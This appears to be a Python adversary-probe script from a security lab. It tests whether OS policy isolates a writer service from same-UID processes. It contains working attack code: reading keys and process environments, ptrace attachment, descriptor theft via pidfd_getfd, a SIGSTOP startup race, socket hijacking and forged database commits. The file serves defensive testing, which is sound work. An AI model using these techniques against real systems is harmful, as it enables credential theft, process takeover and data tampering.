"""Research v0.7.24, adopted from prototypes/writer_os_policy/lab_adversary.py (ADR-005, evidence/v0.7.24/adoption.json).
Release decision: NO-GO. The text below is the prototype's docstring.

Adversary probes of the ADR-003 item 3 lab: a process with the SAME UID, GID and groups as the
writer service, started through any other path (su, cron, a second unit, a shell).

It brings its own copy of the research legacy API (state_store.StateStore.apply). The writer
distribution does not contain that module, but an attacker is not limited to the distribution;
this is why the import closure alone cannot close the bypass and the OS policy has to.

Every probe reports {"ok": bool, "errno": name or null, "detail": str}. "ok" means the attack
step succeeded. Run as:  python -I -B adversary_lab_v0724.py '<json spec>'

With {"mode": "race"} it is started BEFORE the writer: it waits for the writer process to appear,
stops it with SIGSTOP (a same-UID process may signal it), tries to take a directory descriptor of
the state directory through /proc/<pid>/root, lets the writer continue, and after the writer is
ready uses a descriptor it got to commit with the legacy API.

Release decision: NO-GO. Synthetic data only.
"""
from __future__ import annotations

import ctypes
import errno
import json
import os
from pathlib import Path
import signal
import socket
import sys
import time

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))   # root-owned staging directory with the legacy modules

PTRACE_SEIZE = 0x4206
SYS_PIDFD_GETFD = 438           # same number on x86_64 and the asm-generic table (aarch64)


def result(ok, exc=None, detail=''):
    name = None
    if isinstance(exc, OSError) and exc.errno is not None:
        name = errno.errorcode.get(exc.errno, str(exc.errno))
    elif exc is not None:
        name = type(exc).__name__
        detail = detail or str(exc)[:200]
    return {'ok': ok, 'errno': name, 'detail': detail}


def first(routes, fn):
    """Try each (label, args) route; return the first success, else the last failure."""
    last = result(False, detail='no route')
    tried = {}
    for label, args in routes:
        try:
            detail = fn(*args)
            out = result(True, detail=f'{label}: {detail}')
            out['tried'] = tried | {label: 'ok'}
            return out
        except Exception as exc:  # noqa: BLE001 - every failure mode is a probe outcome
            last = result(False, exc, detail=f'{label}')
            tried[label] = last['errno']
    last['tried'] = tried
    return last


def open_rw(path):
    fd = os.open(path, os.O_RDWR)
    os.close(fd)
    return 'opened read-write'


def read_key(path):
    with open(path, 'rb') as fh:
        data = fh.read()
    return f'{len(data)} key bytes'


def legacy_commit(db, key_path):
    import state_store   # research v0.7.22, the legacy direct-write API
    with open(key_path, 'rb') as fh:
        key = fh.read()
    store = state_store.StateStore(db, key=key, journal_mode='DELETE')
    proposal, _ = state_store.prepare_update(store, b'forged by a same-UID process, no anchor intent')
    receipt = store.apply(proposal)
    return f'committed version {receipt.version} without an anchor intent'


def legacy_commit_copy_replace(db, key_path):
    """The same bypass through /proc/<pid>/root. SQLite canonicalises a path by following
    symlinks, and /proc/<pid>/root reads as "/", so it would open the adversary's own view of the
    path (an empty mount point). The adversary does not need SQLite for the path: it copies the
    database out, commits with the legacy API on the copy, and renames the result into place
    inside the writer's directory (same mount, so rename(2) is atomic)."""
    import shutil
    import tempfile
    import state_store
    with open(key_path, 'rb') as fh:
        key = fh.read()
    work = tempfile.mkdtemp(prefix='eq3-adv-')
    try:
        copy = os.path.join(work, 'db.sqlite')
        shutil.copyfile(db, copy)
        store = state_store.StateStore(copy, key=key, journal_mode='DELETE')
        proposal, _ = state_store.prepare_update(store, b'forged by a same-UID process, no anchor intent')
        receipt = store.apply(proposal)
        del store
        staged = os.path.join(os.path.dirname(db), '.eq3-adv.tmp')
        shutil.copyfile(copy, staged)
        os.replace(staged, db)
    finally:
        shutil.rmtree(work, ignore_errors=True)
    return f'committed version {receipt.version} without an anchor intent (copy, legacy apply, rename in place)'


def ptrace_seize(pid):
    libc = ctypes.CDLL(None, use_errno=True)
    libc.ptrace.restype = ctypes.c_long
    libc.ptrace.argtypes = (ctypes.c_long, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p)
    if libc.ptrace(PTRACE_SEIZE, pid, None, None) != 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err))
    return 'attached (full control of the writer: memory, registers, key)'   # detached at exit


def pidfd_getfd(pid):
    libc = ctypes.CDLL(None, use_errno=True)
    libc.syscall.restype = ctypes.c_long
    pidfd = os.pidfd_open(pid)
    try:
        last = 0
        for target in range(0, 64):
            fd = libc.syscall(SYS_PIDFD_GETFD, pidfd, target, 0)
            if fd >= 0:
                link = os.readlink(f'/proc/self/fd/{fd}')
                os.close(fd)
                return f'duplicated writer fd {target} -> {link}'
            last = ctypes.get_errno()
            if last == errno.EPERM:
                break
        raise OSError(last, os.strerror(last))
    finally:
        os.close(pidfd)


def read_file(path):
    with open(path, 'rb') as fh:
        return f'{len(fh.read(4096))} bytes'


def open_ro(path):
    fd = os.open(path, os.O_RDONLY)
    os.close(fd)
    return 'opened'


def rpc_status(sock):
    import writer_wire_v0724
    reply = writer_wire_v0724.client_request(sock, op=writer_wire_v0724.STATUS)
    return f'answered: {reply}'


def socket_rename(sock):
    """Control of the socket path: whoever can rename the socket aside can bind its own at the
    path and answer the client in the writer's name. Restored at once."""
    aside = sock + '.aside'
    os.rename(sock, aside)
    os.rename(aside, sock)
    return 'renamed the socket aside and back (could bind its own and impersonate the writer)'


def socket_dir_bind(sock):
    path = os.path.join(os.path.dirname(sock), '.eq3-adv.sock')
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try:
        s.bind(path)
        os.unlink(path)
    finally:
        s.close()
    return 'bound a socket in the socket directory'


def signal_zero(pid):
    os.kill(pid, 0)
    return 'may send signals (availability: SIGKILL would stop the writer)'


def prlimit_set(pid):
    """prlimit(2) checks only the UIDs, not whether the target is dumpable. The probe writes back the
    limits it read; RLIMIT_FSIZE=0 instead would make every later commit fail (availability)."""
    import resource
    resource.prlimit(pid, resource.RLIMIT_FSIZE, resource.prlimit(pid, resource.RLIMIT_FSIZE))
    return 'may set the resource limits of the writer'


def main(spec):
    pid = spec['pid']
    proc_root = f'/proc/{pid}/root'
    db_routes = [(f'path:{p}', (p,)) for p in spec['db_paths']]
    key_routes = [(f'path:{p}', (p,)) for p in spec['key_paths']]
    commit_routes = [(f'path:{d}', (d, k)) for d, k in zip(spec['db_paths'], spec['key_paths'])]
    commit_routes.append(('proc_root', (proc_root + spec['inside_db'], proc_root + spec['inside_key'])))
    probes = {
        'db_open_rw': first(db_routes, open_rw),
        'key_read': first(key_routes, read_key),
        'proc_fd_list': first([('listdir', (f'/proc/{pid}/fd',))], lambda p: f'{len(os.listdir(p))} fds'),
        'proc_root_db_open_rw': first([('proc_root', (proc_root + spec['inside_db'],))], open_rw),
        'proc_mem_open': first([('mem', (f'/proc/{pid}/mem',))], open_ro),
        'proc_environ_read': first([('environ', (f'/proc/{pid}/environ',))], read_file),
        'ptrace_seize': first([('seize', (pid,))], ptrace_seize),
        'pidfd_getfd': first([('pidfd', (pid,))], pidfd_getfd),
        'signal_zero': first([('kill0', (pid,))], signal_zero),
        'prlimit_set': first([('prlimit', (pid,))], prlimit_set),
        'socket_rename': first([('rename', (spec['socket'],))], socket_rename),
        'socket_dir_bind': first([('bind', (spec['socket'],))], socket_dir_bind),
        # application layer, not the OS policy: the service answers only the client UID
        'rpc_status_as_service_uid': first([('socket', (spec['socket'],))], rpc_status),
    }
    # last, because it changes the state: the actual bypass of the anchor
    probes['legacy_commit'] = first(commit_routes, legacy_commit)
    if not probes['legacy_commit']['ok']:
        # routes into the writer's mount namespace, where SQLite cannot follow the path itself
        tried = probes['legacy_commit']['tried']
        probes['legacy_commit'] = first([('proc_root_copy_replace', commit_routes[-1][1])],
                                        legacy_commit_copy_replace)
        probes['legacy_commit']['tried'] = tried | probes['legacy_commit']['tried']
    return {'identity': {'uid': os.getuid(), 'gid': os.getgid(), 'groups': sorted(os.getgroups())},
            'probes': probes}


def _is_writer(name, uid, suffix):
    try:
        with open(f'/proc/{name}/status') as fh:
            real_uid = next(line.split()[1] for line in fh if line.startswith('Uid:'))
        if real_uid != uid:
            return False
        with open(f'/proc/{name}/cmdline', 'rb') as fh:
            return any(arg.endswith(suffix) for arg in fh.read().split(b'\0'))
    except (OSError, StopIteration):
        return False


def find_writer(marker, deadline):
    """The writer by its real UID (from /proc/<pid>/status: the /proc/<pid> directory itself is
    root-owned while a process is not dumpable) and an argv element naming the lab entry point.
    PIDs are allocated in order, so the newest few PIDs (kernel.ns_last_pid, readable by anyone)
    are polled in a tight loop, with a full /proc scan every few rounds. This process carries the
    marker in its own spec, so it skips itself."""
    uid, me, suffix = str(os.getuid()), os.getpid(), b'/' + marker
    rounds = 0
    while time.monotonic() < deadline:
        rounds += 1
        if rounds % 200 == 0:
            candidates = [n for n in os.listdir('/proc') if n.isdigit()]
        else:
            with open('/proc/sys/kernel/ns_last_pid') as fh:
                last = int(fh.read())
            candidates = [str(pid) for pid in range(last, last - 8, -1) if pid > 0]
        for name in candidates:
            if int(name) != me and _is_writer(name, uid, suffix):
                return int(name)
    return None


def race(spec):
    """Start-up race: the window between execve and the writer's own hardening."""
    deadline = time.monotonic() + spec.get('timeout', 30)
    pid = find_writer(spec['marker'].encode(), deadline)
    out = {'identity': {'uid': os.getuid(), 'gid': os.getgid(), 'groups': sorted(os.getgroups())},
           'seen': pid is not None}
    if pid is None:
        return out
    stopped = False
    try:
        os.kill(pid, signal.SIGSTOP)
        stopped = True
    except OSError as exc:
        out['stop'] = result(False, exc)
    try:
        out['fd_dir_owner_at_first_sight'] = os.stat(f'/proc/{pid}/fd').st_uid
        dirfd = os.open(f'/proc/{pid}/root{spec["inside_state"]}', os.O_RDONLY | os.O_DIRECTORY)
        out['dirfd'] = result(True, detail='kept a descriptor of the state directory')
    except OSError as exc:
        dirfd = None
        out['dirfd'] = result(False, exc)
    finally:
        if stopped:
            os.kill(pid, signal.SIGCONT)
    out['stopped'] = stopped
    while not os.path.exists(spec['go']) and time.monotonic() < deadline:
        time.sleep(0.02)
    if dirfd is not None:
        base = f'/proc/self/fd/{dirfd}'
        out['legacy_commit'] = first([('held_dirfd', (f'{base}/db.sqlite', f'{base}/key'))],
                                     legacy_commit_copy_replace)
        os.close(dirfd)
    return out


if __name__ == '__main__':
    spec = json.loads(sys.argv[1])
    print(json.dumps(race(spec) if spec.get('mode') == 'race' else main(spec), sort_keys=True))
